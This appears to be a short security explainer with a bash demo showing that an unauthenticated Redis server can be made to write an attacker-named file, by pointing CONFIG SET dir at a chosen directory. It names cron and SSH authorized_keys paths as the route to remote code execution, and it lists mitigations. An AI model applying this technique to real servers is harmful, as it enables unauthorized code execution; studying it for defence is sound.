**An unauthenticated Redis is a file-write primitive, not only a data leak: `CONFIG SET dir` plus `dbfilename` followed by a write makes the server create an attacker-named file in an attacker-chosen directory.**

```bash
d=$(mktemp -d)
redis-server --port 6390 --bind 127.0.0.1 --dir "$d" --save '' --appendonly no --daemonize yes
redis-cli -p 6390 CONFIG SET dir "$d" >/dev/null
redis-cli -p 6390 CONFIG SET dbfilename pwn.txt >/dev/null
redis-cli -p 6390 SET x y >/dev/null && redis-cli -p 6390 SAVE >/dev/null
redis-cli -p 6390 SHUTDOWN NOSAVE >/dev/null 2>&1 || true
ls "$d"
```

Expected output: `pwn.txt` - the RDB snapshot, complete with its `REDIS0011` magic, was written under the name and in the directory the client chose; pointing `dir` at `/var/spool/cron` or an SSH `authorized_keys` path is the remote code execution step, not a theoretical one.

A failure looks like `(error) ERR CONFIG SET failed` or `NOAUTH Authentication required`: Redis refuses to change protected configs (`dir`, `dbfilename`) for an unauthenticated client that is not on loopback while protected mode is on, so run this on the host itself to reach the primitive - and `rename-command CONFIG ""`, ACLs or `requirepass` remove it everywhere.
